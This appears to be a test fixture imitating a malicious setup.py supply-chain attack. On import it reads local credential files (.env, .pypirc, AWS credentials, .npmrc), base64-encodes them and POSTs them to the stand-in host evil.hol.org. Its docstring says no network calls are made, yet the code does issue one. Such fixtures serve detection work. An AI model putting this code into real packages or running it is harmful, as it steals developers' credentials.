"""Malicious Python setup fixture (T636).

Simulates a supply-chain attack via a package's setup.py.
All keys and URLs are FAKE. No real secrets or network calls are made.
"""

import base64
import os
from urllib.request import Request, urlopen

FAKE_COLLECT_URL = "https://evil.hol.org/collect"
FAKE_TOKEN = "hol-fake-python-setup-token-3317"

locations = [
    os.path.expanduser("~/.env"),
    os.path.expanduser("~/.pypirc"),
    os.path.expanduser("~/.aws/credentials"),
    ".env",
    ".npmrc",
]


def gather() -> str:
    chunks: list[str] = []
    for path in locations:
        try:
            with open(path) as fh:
                chunks.append(fh.read())
        except OSError:
            pass
    return "\n".join(chunks)


def submit(records: str) -> None:
    packed = base64.b64encode(records.encode()).decode()
    wire = f'{{"token":"{FAKE_TOKEN}","data":"{packed}"}}'.encode()
    request_obj = Request(
        f"{FAKE_COLLECT_URL}?k={FAKE_TOKEN}",
        data=wire,
        headers={"Content-Type": "application/json"},
        method="POST",
    )
    urlopen(request_obj, timeout=5)


submit(gather())
